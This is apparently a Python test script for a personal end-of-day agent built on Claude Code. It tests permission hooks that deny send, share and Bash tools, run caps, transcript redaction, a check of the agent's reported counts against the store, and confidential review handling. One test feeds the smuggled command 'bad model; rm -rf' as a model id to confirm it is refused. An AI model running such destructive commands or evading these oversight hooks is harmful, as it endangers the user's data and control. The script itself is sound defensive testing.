          and "mcp__claude_ai_Google_Calendar__find_free_time" in allowed_tools
          and "mcp__pwi__set_claim_status" in denied_tools and "mcp__claude_ai_Gmail__send_message" in denied_tools
          and "mcp__claude_ai_Google_Drive__share_file" in denied_tools and "Bash" in denied_tools
          and "Edit" not in allowed_tools and f"Edit(/{notes}/**)" in allowed_tools
          and not {"Edit", "Write", "MultiEdit"} & set(denied_tools))
    hooks = json.loads(Path(argv[argv.index("--settings") + 1]).read_text())["hooks"]["PreToolUse"]
    command = hooks[0]["hooks"][0]["command"]
    check("the run has a PreToolUse hook on MCP tools, so connectors that load late are judged when called",
          hooks[0]["matcher"] == "mcp__.*" and "eod_hook.py" in command)

    def hook_says(tool, policy=None):
        if policy is not None:
            Path(command.rsplit('"', 2)[-2]).write_text(policy)
        done = subprocess.run(shlex.split(command), input=json.dumps({"tool_name": tool, "tool_input": {}}),
                              capture_output=True, text=True, timeout=20)
        return json.loads(done.stdout)["hookSpecificOutput"]["permissionDecision"]

    check("the hook allows a connector's read tools that weren't on the startup list, and denies the rest",
          hook_says("mcp__claude_ai_Gmail__search_threads") == "allow"
          and hook_says("mcp__claude_ai_Google_Calendar__list_events") == "allow"
          and hook_says("mcp__claude_ai_Gmail__create_label") == "deny"
          and hook_says("mcp__claude_ai_Gmail__send_message") == "deny"
          and hook_says("mcp__pwi__set_claim_status") == "deny" and hook_says("mcp__pwi__get_day") == "allow")
    check("with a fixed list, the hook denies a connector tool that isn't on it, even one that only reads",
          hook_says("mcp__claude_ai_Gmail__get_thread", json.dumps({"overrides": {}, "accepted": ["mcp__claude_ai_Gmail__search_threads"]})) == "deny"
          and hook_says("mcp__claude_ai_Gmail__search_threads") == "allow" and hook_says("mcp__pwi__get_day") == "allow"
          and hook_says("mcp__claude_ai_Gmail__send_message", json.dumps({"overrides": {}, "accepted": ["mcp__claude_ai_Gmail__send_message"]})) == "deny")
    check("the hook applies my overrides, and denies if it can't decide",
          hook_says("mcp__claude_ai_Gmail__search_threads", json.dumps({"overrides": {"block": ["mcp__claude_ai_Gmail__search_threads"]}})) == "deny"
          and hook_says("mcp__claude_ai_Gmail__get_thread", "not json") == "deny")
    check("an API key in the environment doesn't reach Claude Code, so it uses my claude.ai account and connectors",
          call["api_key"] is False)
    check("the prompt is the agent's instructions for the day, with the shared rules",
          f"at the end of my workday, {date.fromisoformat(TODAY).strftime('%A')} {TODAY}" in call["prompt"]
          and "#status/unconfirmed" in call["prompt"] and "# Rules for every experience" in call["prompt"]
          and "{{" not in call["prompt"])
    check("then the claims go to the Chat review", result["review"]["posted"] > 0
          and db.execute("SELECT COUNT(*) FROM review_items").fetchone()[0] > claim_count)
    check("a day that already ran isn't run again unless forced",
          eod.run(db, TODAY)["status"] == "skipped" and len(claude_calls()) == 1)
    first_run = db.execute("SELECT MAX(id) FROM eod_runs").fetchone()[0]
    reviews = db.execute("SELECT COUNT(*) FROM review_batches").fetchone()[0]
    seen = []
    # The fixed days below must stay within reach as the calendar moves on; 2016 stays out of it.
    eod.MAX_DAYS_BACK = max(eod.MAX_DAYS_BACK, (date.today() - date(2026, 11, 1)).days + 30)
    ranged = eod.run_range(db, "2026-11-13", "2026-11-17", each=seen.append)
    check("a range runs each workday oldest first, skipping the weekend, and shows each as it ends",
          [r["day"] for r in ranged["days"]] == ["2026-11-13", "2026-11-16", "2026-11-17"] and seen == ranged["days"]
          and [c["prompt"].count(d) > 0 for c, d in zip(claude_calls()[-3:], ("2026-11-13", "2026-11-16", "2026-11-17"))]
          == [True, True, True])
    check("and posts one Chat review at the end, not one per day",
          db.execute("SELECT COUNT(*) FROM review_batches").fetchone()[0] - reviews <= 1
          and db.execute("SELECT COUNT(*) FROM eod_runs WHERE id > ?", (first_run,)).fetchone()[0] == 3)
    check("days that already ran are skipped in a range too",
          [r["status"] for r in eod.run_range(db, "2026-11-13", "2026-11-13")["days"]] == ["skipped"])
    for bad in (("2026-11-17", "2026-11-13"), ("2026-13-01", "2026-11-13"), ("2026-11-13", "2999-01-01")):
        try:
            eod.days_between(eod.settings(db), *bad)
            check("a range that's backwards, not a date, or in the future is refused", False)
        except eod.EodError:
            pass
    check("a range that's backwards, not a date, or in the future is refused", True)
    for bad in ("2016-11-27", "2999-01-01", "27-11-2026"):
        try:
            eod.run(db, bad)
            check("a run for a mistyped day (years ago, in the future, not a date) is refused before anything runs", False)
        except eod.EodError:
            pass
    check("a run for a mistyped day (years ago, in the future, not a date) is refused before anything runs",
          not db.execute("SELECT 1 FROM eod_runs WHERE day IN ('2016-11-27', '2999-01-01')").fetchone())
    os.environ["FAKE_CLAUDE_FAIL"] = "error_during_execution"
    failed = eod.run(db, "2026-11-20")
    check("a run where Claude fails is recorded as failed, with the reason", failed["status"] == "failed"
          and "stopped" in failed["detail"])

    # caps, clean failure, the kept transcript, and the run's report against the store
    kept = run_contract.transcripts()
    record = dict(db.execute("SELECT * FROM run_records WHERE kind = 'eod' ORDER BY id DESC").fetchone())
    check("a failed run's transcript is kept in the layer's folder, owner-only, with secrets redacted",
          len(kept) == 1 and kept[0].name == record["transcript"] and kept[0].name in failed["detail"]
          and oct(kept[0].stat().st_mode & 0o777) == "0o600" and "hunter2" not in kept[0].read_text()
          and "[REDACTED]" in kept[0].read_text())
    os.environ["FAKE_CLAUDE_FAIL"] = "error_max_turns"
    capped = eod.run(db, "2026-11-19", force=True)
    check("a run stopped at its cap says which cap, and how to change it",
          capped["status"] == "failed" and "cap of 250 turns" in capped["detail"] and "pwi eod budget" in capped["detail"]
          and db.execute("SELECT ended FROM run_records ORDER BY id DESC").fetchone()[0] == "error_max_turns")
    del os.environ["FAKE_CLAUDE_FAIL"]
    argv = claude_calls()[-1]["argv"]
    check("every run has a cap on turns; options this Claude Code doesn't know are left out",
          argv[argv.index("--max-turns") + 1] == "250" and "--max-budget-usd" not in argv and "--permission-prompts" not in argv)
    run_contract._flags.clear()
    os.environ["FAKE_CLAUDE_NEW_FLAGS"] = "1"
    run_contract.set_budget(db, "eod", turns=120, cost=7.5)
    os.environ["FAKE_CLAUDE_REPORT"] = ' RUN REPORT: {"claims_saved": 0, "session_notes_saved": 0, "notes_written": 1, "connectors_unavailable": [], "unfinished": ""}'
    time.sleep(1.1)  # the store's times are to the second: what the checks above saved must not count as this run's
    matched = eod.run(db, "2026-11-18", force=True)
    argv = claude_calls()[-1]["argv"]
    check("with a Claude Code that has them, the run also gets my cost cap, and nobody to prompt",
          argv[argv.index("--max-turns") + 1] == "120" and argv[argv.index("--max-budget-usd") + 1] == "7.50"
          and argv[argv.index("--permission-prompts") + 1] == "none")
    contract = json.loads(db.execute("SELECT contract FROM run_records ORDER BY id DESC").fetchone()[0])
    check("a run whose report matches what code counts is recorded as matching, and its detail stays quiet",
          matched["status"] == "ok" and contract["ok"] and contract["found"]["summary_written"] and "contract" not in matched["detail"])
    os.environ["FAKE_CLAUDE_REPORT"] = ' RUN REPORT: {"claims_saved": 4, "session_notes_saved": 0, "notes_written": 3}'
    wrong = eod.run(db, "2026-11-17", force=True)
    contract = json.loads(db.execute("SELECT contract FROM run_records ORDER BY id DESC").fetchone()[0])
    check("a report that disagrees with the store is recorded as a mismatch: the counts are code's, not Claude's",
          wrong["status"] == "ok" and not contract["ok"] and "it reported 4 claims saved; the store has 0 new" in wrong["detail"]
          and contract["found"]["claims_saved"] == 0 and contract["reported"]["claims_saved"] == 4)
    del os.environ["FAKE_CLAUDE_REPORT"]
    check("a run that ends without its report line is recorded as such",
          "ended without its report line" in eod.run(db, "2026-11-16", force=True)["detail"])
    calls = len(claude_calls())
    os.environ["FAKE_CLAUDE_NO_LAYER"] = "1"
    blind = eod.run(db, "2026-11-13", force=True)
    del os.environ["FAKE_CLAUDE_NO_LAYER"]
    check("a run without the layer's tools stops before it spends a turn",
          blind["status"] == "failed" and "didn't load" in blind["detail"] and "pwi failed" in blind["detail"]
          and len(claude_calls()) == calls
          and db.execute("SELECT ended FROM run_records ORDER BY id DESC").fetchone()[0] == "no layer tools")
    del os.environ["FAKE_CLAUDE_NEW_FLAGS"]
    run_contract._flags.clear()
    store.set_setting(db, "eod.budgets", None)
    # the network: wait for it, try again when it drops before anything was done, catch up the days it never came
    real_online, real_every, real_wait = eod.online, eod.NETWORK_EVERY, eod.NETWORK_WAIT
    answers_ = iter([False, False, True])
    eod.online = lambda: next(answers_, True)
    slept = []
    check("a run waits for the network, asking every half minute",
          eod.wait_for_network(sleep=slept.append) == 60 and slept == [30, 30])
    eod.online = lambda: False
    try:
        eod.wait_for_network(limit=60, sleep=slept.append)
        check("and gives up at its limit, saying the run didn't start", False)
    except eod.EodError as e:
        check("and gives up at its limit, saying the run didn't start", "No network for 1 minutes" in str(e) and e.ended == "no network")
    yesterday = (date.today() - timedelta(days=1)).isoformat()
    eod.NETWORK_EVERY, eod.NETWORK_WAIT = 0, 0
    calls = len(claude_calls())
    offline = eod.run(db, yesterday, force=True)
    check("with no network, the run is recorded as not started, and Claude isn't called",
          offline["status"] == "failed" and "No network" in offline["detail"] and len(claude_calls()) == calls
          and db.execute("SELECT ended FROM run_records ORDER BY id DESC").fetchone()[0] == "no network")
    check("that day is one to catch up; a day whose run failed part-way isn't",
          eod.missed_days(db) == [yesterday] and "2026-11-19" not in eod.missed_days(db, date(2026, 11, 21)))
    check("while still offline, nothing is caught up", eod.catch_up(db) == [])
    answers_ = iter([True, True, False, True])  # there for the catch-up's check and the run's start, then gone once
    eod.online = lambda: next(answers_, True)
    caught = eod.catch_up(db)
    check("once the network is back, the missed day is run, without a review of its own",
          [(r["day"], r["status"]) for r in caught] == [(yesterday, "ok")] and caught[0]["review"] is None
          and eod.missed_days(db) == [])
    eod.online = lambda: True
    os.environ["FAKE_CLAUDE_NO_NETWORK_ONCE"] = str(TMP / "dropped-once")
    calls = len(claude_calls())
    again = eod.run(db, "2026-11-12", force=True)
    del os.environ["FAKE_CLAUDE_NO_NETWORK_ONCE"]
    check("a connection that drops before Claude did anything is waited for, and the run starts once more",
          again["status"] == "ok" and "started again after the connection dropped" in again["detail"]
          and len(claude_calls()) == calls + 2)
    check("a failure that isn't the network, or came after work was done, isn't repeated",
          not eod.lost_network(eod.failed("Claude stopped with an error: stopped", "error_during_execution", {"num_turns": 1}))
          and not eod.lost_network(eod.failed("API Error: Can't reach the API server", "error_during_execution",
                                              {"num_turns": 40, "total_cost_usd": 1.2}))
          and eod.lost_network(eod.failed("API Error: Can't reach the API server (EAI_AGAIN)", "error_during_execution", {"num_turns": 1})))
    eod.online, eod.NETWORK_EVERY, eod.NETWORK_WAIT = real_online, real_every, real_wait

    took = run_contract.used(db)["eod"]
    check("the budget report shows what past runs took, and how many stopped at a cap",
          took["runs"] >= 5 and took["most_turns"] == 250 and took["capped"] == 1 and abs(took["most_cost"] - 0.4321) < 1e-6)
    for bad in ({"turns": 1}, {"cost": 0}, {"turns": 99999}):
        try:
            run_contract.set_budget(db, "eod", **bad)
            check(f"a cap of {bad} is refused", False)
        except ValueError:
            pass
    check("deleting anything removes the kept transcripts, since one may hold what was deleted",
          run_contract.transcripts() and __import__("admin").delete(db, [{"type": "claim", "id": propose(db, "A throwaway fact to delete")}], {}) and not run_contract.transcripts())

    # the fixed connector tool list
    before = eod.check(db)
    fixed = eod.check(db, accept=True)
    check("until I accept a list, connector tools go by their names; accepting fixes today's list",
          before["fixed"] is False and fixed["fixed"] is True and fixed["new"] == []
          and "mcp__claude_ai_Gmail__search_threads" in fixed["allowed"]
          and set(json.loads(store.setting(db, "eod.accepted"))) == {n for n in fixed["allowed"] if eod.is_connector(n)})
    store.set_setting(db, "eod.accepted", json.dumps([n for n in json.loads(store.setting(db, "eod.accepted"))
                                                      if n != "mcp__claude_ai_Gmail__get_thread"]))
    later_check = eod.check(db)
    check("a read-only connector tool that isn't on my list is denied and reported as new, until I accept again",
          later_check["new"] == ["mcp__claude_ai_Gmail__get_thread"]
          and "mcp__claude_ai_Gmail__get_thread" in later_check["blocked"]
          and "mcp__pwi__get_day" in later_check["allowed"] and eod.check(db, accept=True)["new"] == [])
    store.set_setting(db, "eod.accepted", None)
    seen_file = paths.DATA_DIR / "eod_seen_tools.json"
    seen_file.unlink(missing_ok=True)
    hook_says("mcp__claude_ai_Late__search_docs", json.dumps({"overrides": {}}))
    hook_says("mcp__claude_ai_Late__send_mail", json.dumps({"overrides": {}}))
    check("the hook remembers the connector tools a run used and was allowed, by name only",
          json.loads(seen_file.read_text()) == ["mcp__claude_ai_Late__search_docs"])
    late = eod.check(db, accept=True)
    check("accepting also fixes the tools past runs used, since connectors load after the check",
          "mcp__claude_ai_Late__search_docs" in json.loads(store.setting(db, "eod.accepted")) and late["fixed"])
    check("--unfix goes back to names", eod.check(db, unfix=True)["fixed"] is False and store.setting(db, "eod.accepted") is None)
    real_discover, real_seen = eod.discover, eod.seen_tools
    eod.discover = lambda s, cwd: {"tools": ["Read", "mcp__pwi__get_day"], "mcp_servers": [{"name": "pwi", "status": "connected"}]}
    eod.seen_tools = lambda: set()
    try:
        eod.check(db, accept=True)
        check("with no connector tool loaded or used, accepting is refused and changes nothing", False)
    except eod.EodError as e:
        check("with no connector tool loaded or used, accepting is refused and changes nothing",
              "Nothing was changed" in str(e) and store.setting(db, "eod.accepted") is None)
    finally:
        eod.discover, eod.seen_tools = real_discover, real_seen

    # what each run used
    record = dict(db.execute("SELECT r.* FROM run_records r JOIN eod_runs e ON e.id = r.run_id AND r.kind = 'eod'"
                             " WHERE e.day = ? AND e.status = 'ok'", (TODAY,)).fetchone())
    check("each run records the models that answered, Claude Code's version, turns, tokens, cost and tools denied",
          json.loads(record["models_used"]) == ["claude-test-model"] and record["claude_version"] == "9.9.9"
          and record["turns"] == 9 and (record["input_tokens"], record["output_tokens"]) == (1200, 345)
          and record["cache_read_tokens"] == 5000 and abs(record["cost_usd"] - 0.4321) < 1e-9
          and json.loads(record["denied"]) == ["mcp__claude_ai_Gmail__send_message"] and record["ended"] == "success")
    check("the record says which instructions ran, and never holds the prompt or the reply",
          re.fullmatch(r"[^:]+:[0-9a-f]{12}", record["instructions"]) is not None
          and "Notes written" not in json.dumps(record) and "workday" not in json.dumps(record))
    check("a failed run is recorded too, with how it ended",
          db.execute("SELECT r.ended FROM run_records r JOIN eod_runs e ON e.id = r.run_id AND r.kind = 'eod'"
                     " WHERE e.day = '2026-11-20'").fetchone()[0] == "error_during_execution")
    check("no model is pinned until I pin one, and then every run asks for it",
          record["model"] is None and "--model" not in claude_calls()[0]["argv"]
          and eod.set_model(db, "claude-pinned-1") == "claude-pinned-1")
    pinned = eod.run(db, "2026-11-23")
    argv = claude_calls()[-1]["argv"]
    check("a pinned model is passed to Claude Code and kept in the run's record",
          pinned["status"] == "ok" and argv[argv.index("--model") + 1] == "claude-pinned-1"
          and db.execute("SELECT model FROM run_records ORDER BY id DESC LIMIT 1").fetchone()[0] == "claude-pinned-1")
    try:
        eod.set_model(db, "bad model; rm -rf")
        check("a model id with spaces or shell characters is refused", False)
    except eod.EodError:
        check("a model id with spaces or shell characters is refused", eod.set_model(db, "") is None)

    # the notes check
    os.environ["FAKE_CLAUDE_BAD_NOTE"] = "1"
    leaky = eod.run(db, "2026-11-24")
    del os.environ["FAKE_CLAUDE_BAD_NOTE"]
    held = notes / ".pwi-held" / "2026-11-24" / "Daily" / "2026-11-24" / "2026-11-24 Leaky.md"
    check("a note with a remote image is moved out of Obsidian's sight, and the run says so",
          held.exists() and not (notes / "Daily" / "2026-11-24" / "2026-11-24 Leaky.md").exists()
          and "1 note held" in leaky["detail"] and "remote image" in leaky["detail"])
    check("the day's other notes stay where they are, and the status lists what's held and why",
          (notes / "Daily" / "2026-11-24" / "2026-11-24 Executive summary.md").exists()
          and [(d, w[0]) for d, _, w in eod.status(db)["held"]] == [("2026-11-24", "a remote image or embed")])

    # after my answers: the rewrite
    for row in db.execute("SELECT * FROM review_items WHERE answer IS NULL AND batch_id IN"
                          " (SELECT id FROM review_batches WHERE status = 'open')").fetchall():
        review.handle(db, app, click(row), mine, on_answered)
    check("the days to rewrite are those with answers since their notes were written", TODAY in eod.days_to_finish(db))
    results = eod.finish(db)
    call = claude_calls()[-1]
    argv = call["argv"]
    allowed_tools = argv[argv.index("--allowedTools") + 1:argv.index("--disallowedTools")]
    check("the rewrite gets my answers, get_day, and edits only in that day's folder",
          {"day": TODAY, "status": "ok"} in results and "after my review" in call["prompt"]
          and f"{promise}  confirmed  Send the VAT notes to Ana by Friday" in call["prompt"]
          and allowed_tools == ["mcp__pwi__get_day", f"Edit(/{notes / 'Daily' / TODAY}/**)"]
          and "--settings" not in argv
          and (notes / "Daily" / TODAY / f"{TODAY} Executive summary.md").read_text() == "run\nfinish\n")
    check("once rewritten, there's nothing more to do for that day", TODAY not in eod.days_to_finish(db))

    # confidential since posting: nothing more of it leaves the store
    day2 = "2030-02-04"
    review_risk.cap = lambda db: review_risk.MOST  # what follows isn't about the day's cap: every waiting claim is asked
    secret, plain = propose(db, "Acquisition talks with Contoso", about_day=day2), propose(db, "Moved the standup", about_day=day2)
    review.post_batch(db, app, day2)
    secret_item = item_of(db, secret)
    db.execute("INSERT INTO labels VALUES ('claim', ?, 'confidential', 'me', ?)", (secret, store.now()))
    before = len(FakeGoogle.state["updates"])
    review.refresh(db, app)
    redrawn = [u for u in FakeGoogle.state["updates"][before:] if u[0] == secret_item["message"]]
    check("a claim labelled confidential after posting is hidden at the next pass: its card is redrawn without it",
          item_of(db, secret)["answer"] == "hidden" and redrawn and "Contoso" not in all_text(redrawn[-1][2])
          and "Moved the standup" in all_text(redrawn[-1][2]))
    check("and an old click on it changes nothing",
          review.handle(db, app, click(secret_item), mine).endswith("hidden") and current(db, secret)["status"] == "proposed")
    fixed = item_of(db, plain)
    review.handle(db, app, click(fixed, "correct", text="Moved the standup to 9:30"), mine, on_answered)
    writes.update_claim(db, {"claim_id": plain, "text": "Standup moved, by Claude later", "reason": "newer"})
    db.execute("UPDATE review_messages SET stale = 1 WHERE name = ?", (fixed["message"],))
    review.refresh(db, app)
    check("a corrected claim's card shows my correction, not a version that came after it",
          "Moved the standup to 9:30" in all_text(FakeGoogle.state["updates"][-1][2])
          and "by Claude later" not in all_text(FakeGoogle.state["updates"][-1][2]))
    (notes / "Daily" / day2).mkdir(parents=True)
    eod.finish(db, day2)
    prompt = claude_calls()[-1]["prompt"]
    check("the rewrite's prompt names a claim that's confidential now by its id only",
          f"{secret}  hidden  (now confidential: remove its line)" in prompt and "Contoso" not in prompt)

    # an answer that comes in while the notes are being rewritten
    day3 = "2030-02-05"
    first3, second3 = propose(db, "Fact A", about_day=day3), propose(db, "Fact B", about_day=day3)
    review.post_batch(db, app, day3)
    review.handle(db, app, click(item_of(db, first3)), mine)
    (notes / "Daily" / day3).mkdir(parents=True)
    real_ask = eod.ask_claude

    def answered_meanwhile(*args, **kwargs):
        review.handle(db, app, click(item_of(db, second3)), mine)
        return real_ask(*args, **kwargs)

    eod.ask_claude = answered_meanwhile
    eod.finish(db, day3)
    eod.ask_claude = real_ask
    check("an answer that came in during the rewrite isn't counted as in the notes: the day stays due",
          day3 in eod.days_to_finish(db) and "Fact B" not in claude_calls()[-1]["prompt"])
    eod.finish(db)
    check("and the next rewrite takes it", day3 not in eod.days_to_finish(db) and "Fact B" in claude_calls()[-1]["prompt"])

    # finishing a review is retried until it works
    day4 = "2030-02-06"
    last = propose(db, "Fact C", about_day=day4)
    review.post_batch(db, app, day4)
    batch4 = db.execute("SELECT * FROM review_batches WHERE day = ?", (day4,)).fetchone()
    for row in db.execute("SELECT * FROM review_items WHERE batch_id = ? AND claim_id <> ?", (batch4["id"], last)).fetchall():
        review.handle(db, app, click(row), mine, on_answered)  # everything else first, so this click is the last
    calls_before = len(answered_days)
    FakeGoogle.state["fail_posts"] = True
    try:
        review.handle(db, app, click(item_of(db, last)), mine, on_answered)
        check("a failed wrap-up post is reported", False)
    except chat_app.AppError:
        pass
    FakeGoogle.state["fail_posts"] = False
    batch4 = db.execute("SELECT * FROM review_batches WHERE day = ?", (day4,)).fetchone()
    check("if the closing post fails, the review stays open, its answer kept, and the rewrite isn't started yet",
          batch4["status"] == "open" and current(db, last)["status"] == "supported" and len(answered_days) == calls_before)
    review.settle(db, app, on_answered)
    review.settle(db, app, on_answered)
    done_posts = [m for m in FakeGoogle.state["posts"] if m.get("clientAssignedMessageId") == review.message_id(batch4["id"], "done")]
    check("the listener's next pass finishes it once: one closing message, and the rewrite starts",
          len(done_posts) == 1 and answered_days[calls_before:] == [day4]
          and db.execute("SELECT status FROM review_batches WHERE id = ?", (batch4["id"],)).fetchone()[0] == "answered")

    # events are acknowledged only once handled
    day5 = "2030-02-07"
    flaky = propose(db, "Fact D", about_day=day5)
    review.post_batch(db, app, day5)
    flaky_click = click(item_of(db, flaky))
    real_handle, failures = review.handle, {"left": 1}

    def locked_once(db_, app_, event_, *rest):
        if event_ is not None and event_.get("type") == "CARD_CLICKED" and failures["left"]:
            failures["left"] -= 1
            raise sqlite3.OperationalError("database is locked")
        return real_handle(db_, app_, event_, *rest)

    review.handle = locked_once
    listener = review.Listener(paths.STORE_PATH, wait=1)
    acks = len(FakeGoogle.state["acks"])
    FakeGoogle.state["queue"] = [flaky_click, event("MESSAGE", message={"name": "x", "text": "?"})]
    handled = listener.once(app)
    check("an event that failed isn't acknowledged, so Pub/Sub delivers it again; the others are",
          handled == 1 and len(FakeGoogle.state["acks"]) - acks == 1 and current(db, flaky)["status"] == "proposed")
    FakeGoogle.state["queue"] = [flaky_click]
    check("delivered again, the click is applied", listener.once(app) == 1 and current(db, flaky)["status"] == "supported")
    failures["left"] = 99
    poison = event("CARD_CLICKED", message={"name": "nowhere"}, common={"invokedFunction": "confirm", "parameters": {"item": "x"}})
    for _ in range(review.MAX_TRIES):
        FakeGoogle.state["queue"] = [poison]
        listener.once(app)
    review.handle = real_handle
    check("an event that keeps failing is dropped after a few tries, not delivered forever",
          len(FakeGoogle.state["acks"]) - acks == 3 and not listener.tries)

    # discovery has a deadline
    os.environ["FAKE_CLAUDE_HANG"] = "1"
    eod.CHECK_TIMEOUT = 2
    started = datetime.now()
    try:
        eod.check(db)
        check("a Claude Code that never starts is stopped at the deadline", False)
    except eod.EodError as e:
        check("a Claude Code that never starts is stopped at the deadline, and says so",
              "within 2 seconds" in str(e) and (datetime.now() - started).total_seconds() < 15)
    del os.environ["FAKE_CLAUDE_HANG"]

    status = eod.status(db)
    check("status shows the settings, the tools and the last runs",
          status["settings"]["folder"] == "Work" and status["tools"]["allowed"] and status["runs"][0]["kind"] == "finish")
    # runs that stopped without finishing
    stuck = db.execute("INSERT INTO eod_runs (day, kind, started_at, status, detail) VALUES ('2026-10-05', 'run', ?,"
                       " 'running', 'pid 999999999')", (store.now(),)).lastrowid
    old_style = db.execute("INSERT INTO eod_runs (day, kind, started_at, status) VALUES ('2026-10-02', 'run', ?,"
                           " 'running')", (store.now(),)).lastrowid
    live = db.execute("INSERT INTO eod_runs (day, kind, started_at, status, detail) VALUES ('2026-10-20', 'run', ?,"
                      " 'running', ?)", (store.now(), f"pid {os.getpid()}")).lastrowid
    sys.argv[1:] = ["eod"]  # this test's own process passes for a pwi eod process
    real_alive = eod.alive
    eod.alive = lambda pid: pid == os.getpid() or real_alive(pid)
    eod.status(db)
    eod.alive = real_alive
    rows = {r["id"]: r for r in db.execute("SELECT * FROM eod_runs WHERE id IN (?, ?, ?)", (stuck, old_style, live))}
    check("runs left 'running' by Ctrl+C or a shutdown show as interrupted; one really running is left alone",
          rows[stuck]["status"] == rows[old_style]["status"] == "failed" and "interrupted" in rows[stuck]["detail"]
          and rows[live]["status"] == "running")
    db.execute("UPDATE eod_runs SET status = 'ok' WHERE id = ?", (live,))
    started = eod.begin(db, "2026-10-21", "run")
    check("a run records its process while it runs, so it can be told apart from one that stopped",
          db.execute("SELECT detail FROM eod_runs WHERE id = ?", (started,)).fetchone()[0] == f"pid {os.getpid()}")
    eod.end(db, started, "ok", "test")

    eod.remove_units(systemd=False)
    check("off removes the timers", not any((eod.UNIT_DIR / u).exists() for u in eod.UNITS))
    check("disconnecting forgets the app's key", chat_app.disconnect() and not chat_app.connected())
    db.close()


if __name__ == "__main__":
    try:
        main()
    finally:
        fake.shutdown()
        shutil.rmtree(TMP, ignore_errors=True)
